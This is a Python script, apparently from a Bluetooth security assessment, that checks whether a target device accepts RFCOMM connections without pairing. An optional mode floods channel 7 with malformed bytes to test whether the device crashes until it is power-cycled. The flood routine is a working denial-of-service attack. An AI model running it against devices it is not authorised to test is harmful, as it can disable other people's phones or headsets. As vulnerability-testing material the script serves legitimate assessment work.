#!/usr/bin/env python3
"""
bt-unauth-check.py - Test for unauthenticated Bluetooth RFCOMM access and DoS vulnerability

Checks:
1. Whether target accepts RFCOMM connections without pairing
2. Whether target is vulnerable to HFP DoS (optional)

Usage:
    ./bt-unauth-check.py <MAC>
    ./bt-unauth-check.py <MAC> --dos-test
    ./bt-unauth-check.py <MAC> --channels 1,2,7
"""

import argparse
import os
import subprocess
import sys
import time


def run(cmd, timeout=10):
    """Run command and return (success, output)."""
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return result.returncode == 0, result.stdout + result.stderr
    except subprocess.TimeoutExpired:
        return False, "timeout"
    except Exception as e:
        return False, str(e)


def check_not_paired(mac):
    """Verify device is not paired/trusted."""
    # Remove any existing pairing
    run(["bluetoothctl", "remove", mac], timeout=5)
    time.sleep(1)

    # Check state
    success, output = run(["bluetoothctl", "info", mac], timeout=5)

    paired = "Paired: yes" in output
    bonded = "Bonded: yes" in output
    trusted = "Trusted: yes" in output

    return not paired and not bonded and not trusted


def establish_acl(mac):
    """Establish ACL link."""
    success, _ = run(["hcitool", "cc", mac], timeout=10)
    time.sleep(0.5)
    return success


def release_rfcomm():
    """Release rfcomm device."""
    run(["rfcomm", "release", "hci0"], timeout=2)
    time.sleep(0.2)


def test_rfcomm_channel(mac, channel):
    """Test if RFCOMM channel accepts connection without pairing."""
    release_rfcomm()

    # Start rfcomm connect in background
    proc = subprocess.Popen(
        ["rfcomm", "connect", "hci0", mac, str(channel)],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT
    )

    # Wait for device to appear
    dev = "/dev/rfcomm0"
    for _ in range(30):
        if os.path.exists(dev):
            proc.terminate()
            release_rfcomm()
            return True, "connected"
        time.sleep(0.1)

    proc.terminate()
    try:
        out = proc.stdout.read().decode()
    except:
        out = ""

    release_rfcomm()

    if "Connection refused" in out:
        return False, "refused"
    elif "resource busy" in out.lower():
        return False, "busy"
    else:
        return False, out.strip()[:50] if out else "timeout"


def test_dos_vulnerability(mac, channel=7):
    """Test if device is vulnerable to HFP DoS."""
    print(f"\n[*] Testing DoS vulnerability on channel {channel}...")

    release_rfcomm()
    establish_acl(mac)

    proc = subprocess.Popen(
        ["rfcomm", "connect", "hci0", mac, str(channel)],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT
    )

    dev = "/dev/rfcomm0"
    for _ in range(30):
        if os.path.exists(dev):
            break
        time.sleep(0.1)
    else:
        proc.terminate()
        release_rfcomm()
        return False, "connect_failed"

    print(f"[*] Connected, sending malformed payloads...")

    try:
        fd = os.open(dev, os.O_RDWR | os.O_NONBLOCK)

        # Send DoS-inducing payloads
        payloads_sent = 0
        for i in range(25):
            try:
                os.write(fd, b"\xff" * 1024)
                os.write(fd, b"\x00" * 512)
                os.write(fd, os.urandom(2048))
                payloads_sent += 3
            except:
                pass
            time.sleep(0.02)

        os.close(fd)
        print(f"[*] Sent {payloads_sent} payloads")

    except Exception as e:
        print(f"[!] Error during payload send: {e}")

    proc.terminate()
    release_rfcomm()

    # Wait and test if device is still responsive
    print("[*] Waiting 3s then checking if device is still responsive...")
    time.sleep(3)

    # Try to reconnect
    connected, status = test_rfcomm_channel(mac, channel)

    if not connected:
        return True, "dos_confirmed"
    else:
        return False, "device_still_responsive"


def main():
    parser = argparse.ArgumentParser(
        description="Test for unauthenticated Bluetooth RFCOMM access and DoS vulnerability"
    )
    parser.add_argument("mac", help="Target Bluetooth MAC address")
    parser.add_argument("--channels", default="1,2,7",
                        help="RFCOMM channels to test (default: 1,2,7)")
    parser.add_argument("--dos-test", action="store_true",
                        help="Also test for DoS vulnerability (may crash target)")
    parser.add_argument("--skip-unpair", action="store_true",
                        help="Skip removing existing pairing (for testing)")

    args = parser.parse_args()

    mac = args.mac.upper()
    channels = [int(c) for c in args.channels.split(",")]

    print(f"=" * 60)
    print(f"Bluetooth Unauthenticated Access Check")
    print(f"Target: {mac}")
    print(f"Channels: {channels}")
    print(f"=" * 60)

    # Check we're root
    if os.geteuid() != 0:
        print("[!] Warning: Not running as root, may fail")

    # Ensure not paired
    if not args.skip_unpair:
        print("\n[*] Removing any existing pairing...")
        if not check_not_paired(mac):
            print("[!] Warning: Could not confirm device is unpaired")

    # Establish ACL
    print(f"\n[*] Establishing ACL link to {mac}...")
    if not establish_acl(mac):
        print("[!] Failed to establish ACL link")
        print("[!] Device may be out of range or not discoverable")
        sys.exit(1)

    print("[+] ACL link established")

    # Test each channel
    print("\n[*] Testing RFCOMM channels without pairing...")
    results = {}
    vulnerable = False

    for ch in channels:
        connected, status = test_rfcomm_channel(mac, ch)
        results[ch] = (connected, status)

        if connected:
            print(f"    CH {ch}: \033[91mOPEN (NO AUTH)\033[0m")
            vulnerable = True
        else:
            print(f"    CH {ch}: closed ({status})")

    # Summary
    print("\n" + "=" * 60)
    print("RESULTS")
    print("=" * 60)

    if vulnerable:
        print("\n\033[91m[!] VULNERABLE: Device accepts unauthenticated RFCOMM connections\033[0m")
        print("\nOpen channels:")
        for ch, (connected, status) in results.items():
            if connected:
                print(f"  - Channel {ch}")

        print("\nFindings:")
        print("  - FINDING-003: Unauthenticated Bluetooth access")
        print("  - Any device in range can connect without pairing")
    else:
        print("\n[+] Device appears to require authentication for RFCOMM")

    # DoS test
    if args.dos_test and vulnerable:
        dos_vulnerable, dos_status = test_dos_vulnerability(mac)

        print("\n" + "=" * 60)
        print("DoS TEST RESULTS")
        print("=" * 60)

        if dos_vulnerable:
            print("\n\033[91m[!] VULNERABLE: Device susceptible to RFCOMM DoS\033[0m")
            print("\nFindings:")
            print("  - FINDING-001: HFP RFCOMM Persistent DoS (CRITICAL)")
            print("  - Device requires power cycle to recover")
        else:
            print("\n[+] Device recovered from DoS test")

    print()
    return 0 if not vulnerable else 1


if __name__ == "__main__":
    sys.exit(main())
